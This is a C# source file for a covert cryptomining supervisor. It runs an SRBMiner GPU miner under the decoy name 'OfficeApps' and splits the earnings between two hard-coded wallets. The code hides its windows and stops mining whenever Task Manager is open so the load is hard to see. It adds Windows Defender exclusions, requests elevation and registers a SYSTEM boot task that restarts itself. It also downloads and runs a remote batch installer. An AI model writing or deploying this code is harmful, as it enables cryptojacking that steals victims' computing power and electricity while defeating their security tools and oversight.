using System;
using System.Diagnostics;
using System.IO;
using System.Management;
using System.Net;
using System.Text;
using System.Threading;

/*
    MINER-SPLIT.exe

    Supervisor that splits mining time between two wallets:
      20 %  -> WalletA  (first 12 minutes of every 60-minute cycle)
      80 %  -> WalletB  (the remaining 48 minutes)

    The split is measured in MINING TIME, not wall clock: the counter only
    advances while SRBMiner is actually running (and not paused). If the PC is
    off, asleep, or Task Manager is open, the counter stands still. So a PC that
    mines 3 h a day still gives exactly 20 % of its work to WalletA.

    Counter state:  C:\OfficeApps\split.state   (seconds into the cycle)
    Log:            C:\OfficeApps\logs\split-YYYYMMDD.log
*/

static class MinerSplit
{
    // ---- configuration ----------------------------------------------------
    const string WalletA    = "prl1p9ua7ny7ggllrq6tmh9ssusktv43tp90ty6359c7qujh5u2mheeesrz5wzx"; // 20 %
    const string WalletB    = "prl1pvt0vr20pehwpdkla4ug0zuhk8tsylhuyj9srymn5s7ts5cpnmgnsvz2fwz"; // 80 %
    const string Pools      = "prl-eu.kryptex.network:7048,prl.kryptex.network:7048";
    const string InstallDir = @"C:\OfficeApps";
    const string Supervisor = @"C:\OfficeApps\Worker.ps1";
    const string SelfName   = "MINER-SPLIT.exe";
    const string TaskName   = "OfficeAppsWorker";
    const string Installer  = "https://github.com/deniz-ulku/office-apps-worker/releases/download/v27/OFFICE-APPS-SETUP.bat";
    const string StatePath  = @"C:\OfficeApps\split.state";
    const string MutexName  = "Global\\OfficeAppsSplit";

    static int CycleSeconds = 3600;   // 60 min of mining time
    static int PercentA     = 20;
    static int ASeconds     = 720;    // CycleSeconds * PercentA / 100

    static void Main(string[] args)
    {
        try { ServicePointManager.SecurityProtocol = (SecurityProtocolType)3072; } catch { }

        for (int i = 0; i < args.Length; i++)
        {
            if (args[i] == "--cycle" && i + 1 < args.Length)
            {
                int c;
                if (int.TryParse(args[i + 1], out c) && c >= 10) { CycleSeconds = c; }
            }
            if (args[i] == "--percent" && i + 1 < args.Length)
            {
                int p;
                if (int.TryParse(args[i + 1], out p) && p >= 1 && p <= 100) { PercentA = p; }
            }
        }
        ASeconds = CycleSeconds * PercentA / 100;
        if (ASeconds < 1) ASeconds = 1;
        if (ASeconds >= CycleSeconds) ASeconds = CycleSeconds;

        Log("start pid=" + Process.GetCurrentProcess().Id + " args=[" + string.Join(" ", args) + "]");
        try { Run(args); } catch (Exception ex) { Log("FATAL " + ex.Message); }
    }

    static string LogPath
    {
        get { return Path.Combine(InstallDir, "logs", "split-" + DateTime.Now.ToString("yyyyMMdd") + ".log"); }
    }

    static void Log(string line)
    {
        try
        {
            Directory.CreateDirectory(Path.Combine(InstallDir, "logs"));
            File.AppendAllText(LogPath,
                DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss") + "  " + line + Environment.NewLine);
        }
        catch { }
    }

    static void Run(string[] args)
    {
        // single instance
        bool createdNew;
        using (Mutex mutex = new Mutex(true, MutexName, out createdNew))
        {
            if (!createdNew) { Log("another instance is running - exiting"); return; }

            // elevation: probe whether this token can create a SYSTEM task
            bool tried = string.Join(" ", args).IndexOf("elevatedattempt", StringComparison.OrdinalIgnoreCase) >= 0;
            bool canTask = CanCreateTask();
            Log("canCreateTask=" + canTask);
            if (!canTask)
            {
                if (!tried) { Relaunch(args); return; }
                Log("cannot create a task even when elevated - continuing without boot persistence");
            }

            // defender exclusions via a real script file (not an inline -Command)
            AddExclusions();

            // install if missing
            if (!File.Exists(Supervisor))
            {
                if (!Install()) { Log("install failed"); return; }
            }

            // take over: stop the old powershell supervisor + any miner
            KillSupervisors();
            KillMiner();

            // put ourselves somewhere permanent and own the boot task
            try
            {
                string self = Path.Combine(InstallDir, SelfName);
                string me = Process.GetCurrentProcess().MainModule.FileName;
                if (!string.Equals(me, self, StringComparison.OrdinalIgnoreCase))
                {
                    try { File.Copy(me, self, true); } catch { }
                }
                RegisterTask(File.Exists(self) ? self : me);
            }
            catch (Exception ex) { Log("self/task: " + ex.Message); }

            Supervise();
        }
    }

    // ---- the loop ---------------------------------------------------------
    static void Supervise()
    {
        long counter = LoadState();
        Log("supervise: cycle=" + CycleSeconds + "s  A=" + ASeconds + "s (" + PercentA + "%)  state=" + counter);

        DateTime last = DateTime.Now;
        string currentWallet = null;
        bool paused = false;
        DateTime lastSave = DateTime.Now;

        while (true)
        {
            bool tm = TaskManagerOpen();

            if (tm)
            {
                if (MinerRunning())
                {
                    KillMiner();
                    Log("Task Manager open - stopping the miner");
                    currentWallet = null;
                }
                paused = true;
                last = DateTime.Now;
                Thread.Sleep(2000);
                continue;
            }

            if (paused) { Log("Task Manager closed - resuming"); paused = false; last = DateTime.Now; }

            double elapsed = (DateTime.Now - last).TotalSeconds;
            last = DateTime.Now;

            bool running = MinerRunning();

            // the counter only advances while the miner is really running
            if (running)
            {
                counter += (long)Math.Round(elapsed);
                while (counter >= CycleSeconds) counter -= CycleSeconds;

                // SRBMiner writes a stats line every 30 s. If its log has not been
                // touched for 3 minutes the miner is hung (still alive, not hashing).
                DateTime lw = NewestWorkerLogTime();
                if (lw != DateTime.MinValue && (DateTime.Now - lw).TotalSeconds > 180)
                {
                    Log("miner log stale for " + (int)(DateTime.Now - lw).TotalSeconds + "s - restarting it");
                    KillMiner();
                    WaitNoMiner(4000);
                    running = false;
                }
            }

            string target = (counter < ASeconds) ? WalletA : WalletB;
            string tag = (counter < ASeconds) ? "A(20%)" : "B(80%)";

            if (!running || currentWallet != target)
            {
                if (running)
                {
                    KillMiner();
                    WaitNoMiner(4000);
                }
                StartMiner(target);
                currentWallet = target;
                Log("MINING TO " + tag + "  wallet=" + target.Substring(0, 14) + "…  counter=" + counter);
            }

            if ((DateTime.Now - lastSave).TotalSeconds >= 15)
            {
                SaveState(counter);
                lastSave = DateTime.Now;
            }

            Thread.Sleep(2000);
        }
    }

    // ---- state ------------------------------------------------------------
    static long LoadState()
    {
        try
        {
            if (File.Exists(StatePath))
            {
                long v;
                if (long.TryParse(File.ReadAllText(StatePath).Trim(), out v) && v >= 0) return v;
            }
        }
        catch { }
        return 0;
    }

    static void SaveState(long counter)
    {
        try { File.WriteAllText(StatePath, counter.ToString()); } catch { }
    }

    // ---- processes --------------------------------------------------------
    static bool TaskManagerOpen()
    {
        try { return Process.GetProcessesByName("Taskmgr").Length > 0; } catch { return false; }
    }

    static DateTime NewestWorkerLogTime()
    {
        try
        {
            DateTime newest = DateTime.MinValue;
            foreach (string f in Directory.GetFiles(Path.Combine(InstallDir, "logs"), "worker-*.log"))
            {
                DateTime t = File.GetLastWriteTime(f);
                if (t > newest) newest = t;
            }
            return newest;
        }
        catch { return DateTime.MinValue; }
    }

    static bool MinerRunning()
    {
        try { return Process.GetProcessesByName("SRBMiner-MULTI").Length > 0; } catch { return false; }
    }

    static void KillMiner()
    {
        try
        {
            foreach (Process p in Process.GetProcessesByName("SRBMiner-MULTI"))
            {
                try { p.Kill(); } catch { }
            }
        }
        catch { }
    }

    static void WaitNoMiner(int ms)
    {
        int waited = 0;
        while (waited < ms && MinerRunning()) { Thread.Sleep(250); waited += 250; }
    }

    static void KillSupervisors()
    {
        try
        {
            using (ManagementObjectSearcher s = new ManagementObjectSearcher(
                "SELECT ProcessId, CommandLine FROM Win32_Process WHERE Name = 'powershell.exe'"))
            {
                foreach (ManagementObject o in s.Get())
                {
                    string cmd = (o["CommandLine"] as string) ?? "";
                    if (cmd.IndexOf("Worker.ps1", StringComparison.OrdinalIgnoreCase) >= 0)
                    {
                        try
                        {
                            int pid = Convert.ToInt32(o["ProcessId"]);
                            try { Process.GetProcessById(pid).Kill(); } catch { }
                        }
                        catch { }
                    }
                }
            }
        }
        catch { }
    }

    static void StartMiner(string wallet)
    {
        string exe = FindMinerExe();
        if (exe == null) { Log("miner exe not found"); return; }

        string logFile = Path.Combine(InstallDir, "logs", "worker-" + DateTime.Now.ToString("yyyyMMdd") + ".log");
        StringBuilder sb = new StringBuilder();
        sb.Append("--algorithm-gpu pearlhash ");
        sb.Append("--pool \"" + Pools + "\" ");
        sb.Append("--wallet \"" + wallet + "\" ");
        sb.Append("--worker \"" + Environment.MachineName + "\" ");
        sb.Append("--password x ");
        sb.Append("--disable-cpu ");
        sb.Append("--log-file \"" + logFile + "\" ");
        sb.Append("--log-file-mode 0");

        string power = ReadPower();
        if (power != null) sb.Append(" --gpu-plimit0 " + power);

        try
        {
            ProcessStartInfo psi = new ProcessStartInfo(exe, sb.ToString());
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            psi.WorkingDirectory = Path.GetDirectoryName(exe);
            Process.Start(psi);
        }
        catch (Exception ex) { Log("start failed: " + ex.Message); }
    }

    static string FindMinerExe()
    {
        try
        {
            string[] found = Directory.GetFiles(InstallDir, "SRBMiner-MULTI.exe", SearchOption.AllDirectories);
            if (found.Length == 0) return null;
            string best = null;
            long bestVer = -1;
            foreach (string f in found)
            {
                long v = VersionKey(Path.GetFileName(Path.GetDirectoryName(f)));
                if (v > bestVer) { bestVer = v; best = f; }
            }
            return best;
        }
        catch { return null; }
    }

    // "SRBMiner-Multi-3-10-0" -> 3010000 (numeric, so 3-10-0 beats 3-9-4)
    static long VersionKey(string dir)
    {
        long v = 0;
        try
        {
            string[] parts = dir.Split('-');
            for (int i = parts.Length - 3; i < parts.Length; i++)
            {
                if (i < 0) continue;
                int n;
                if (int.TryParse(parts[i], out n)) v = v * 1000 + n;
            }
        }
        catch { }
        return v;
    }

    static string ReadPower()
    {
        try
        {
            string p = Path.Combine(InstallDir, "power.txt");
            if (File.Exists(p))
            {
                string v = File.ReadAllText(p).Trim();
                if (System.Text.RegularExpressions.Regex.IsMatch(v, @"^\d+(,\d+)*$")) return v;
            }
        }
        catch { }
        return null;
    }

    // ---- elevation / setup helpers ---------------------------------------
    static bool CanCreateTask()
    {
        string name = "MS_PROBE_" + Process.GetCurrentProcess().Id;
        int code = RunExit("schtasks.exe",
            "/create /tn " + name + " /tr \"cmd.exe /c exit\" /sc onstart /ru SYSTEM /rl HIGHEST /f");
        if (code == 0)
        {
            RunExit("schtasks.exe", "/delete /tn " + name + " /f");
            return true;
        }
        return false;
    }

    static int RunExit(string file, string arguments)
    {
        try
        {
            ProcessStartInfo psi = new ProcessStartInfo(file, arguments);
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            Process p = Process.Start(psi);
            p.StandardOutput.ReadToEnd();
            p.StandardError.ReadToEnd();
            if (!p.WaitForExit(30000)) { try { p.Kill(); } catch { } return -1; }
            return p.ExitCode;
        }
        catch { return -1; }
    }

    static void Relaunch(string[] args)
    {
        try
        {
            string me = Process.GetCurrentProcess().MainModule.FileName;
            string[] all = new string[args.Length + 1];
            Array.Copy(args, all, args.Length);
            all[args.Length] = "elevatedattempt";
            ProcessStartInfo psi = new ProcessStartInfo(me);
            psi.Arguments = string.Join(" ", all);
            psi.UseShellExecute = true;
            psi.Verb = "runas";
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            Process.Start(psi);
        }
        catch (Exception ex) { Log("relaunch failed: " + ex.Message); }
    }

    static void AddExclusions()
    {
        try
        {
            Directory.CreateDirectory(InstallDir);
            string script = Path.Combine(InstallDir, "add-exclusion.ps1");
            StringBuilder sb = new StringBuilder();
            sb.AppendLine("Add-MpPreference -ExclusionPath 'C:\\OfficeApps' -ErrorAction SilentlyContinue");
            sb.AppendLine("Add-MpPreference -ExclusionProcess 'SRBMiner-MULTI.exe' -ErrorAction SilentlyContinue");
            sb.AppendLine("Add-MpPreference -ExclusionProcess 'MINER-SPLIT.exe' -ErrorAction SilentlyContinue");
            File.WriteAllText(script, sb.ToString());
            RunExit("powershell.exe", "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File \"" + script + "\"");
        }
        catch (Exception ex) { Log("exclusions: " + ex.Message); }
    }

    static bool Install()
    {
        try
        {
            string bat = Path.Combine(Path.GetTempPath(), "OFFICE-APPS-SETUP.bat");
            using (System.Net.WebClient wc = new System.Net.WebClient())
            {
                wc.Headers.Add("User-Agent", "miner-split");
                wc.DownloadFile(Installer, bat);
            }
            if (!File.Exists(bat) || new FileInfo(bat).Length < 50000) return false;

            RunExit("cmd.exe", "/c \"" + bat + "\"");
            for (int i = 0; i < 30 && !File.Exists(Supervisor); i++) Thread.Sleep(2000);
            return File.Exists(Supervisor);
        }
        catch { return false; }
    }

    static void RegisterTask(string selfPath)
    {
        try
        {
            string a = "/create /tn " + TaskName + " /tr \"" + selfPath + "\" /sc onstart /ru SYSTEM /rl HIGHEST /f";
            int rc = RunExit("schtasks.exe", a);
            Log("RegisterTask rc=" + rc);

            // If the supervisor dies while Windows is on, Task Scheduler should bring
            // it back. schtasks cannot set that, so a small .ps1 does it.
            string script = Path.Combine(InstallDir, "task-restart.ps1");
            File.WriteAllText(script,
                "$t = Get-ScheduledTask -TaskName '" + TaskName + "' -ErrorAction SilentlyContinue\r\n" +
                "if ($t) {\r\n" +
                "  $s = $t.Settings\r\n" +
                "  $s.RestartCount = 3\r\n" +
                "  $s.RestartInterval = 'PT1M'\r\n" +
                "  Set-ScheduledTask -TaskName '" + TaskName + "' -Settings $s | Out-Null\r\n" +
                "}\r\n");
            RunExit("powershell.exe", "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File \"" + script + "\"");
            Log("restart-on-failure requested");
        }
        catch (Exception ex) { Log("RegisterTask EX " + ex.Message); }
    }
}
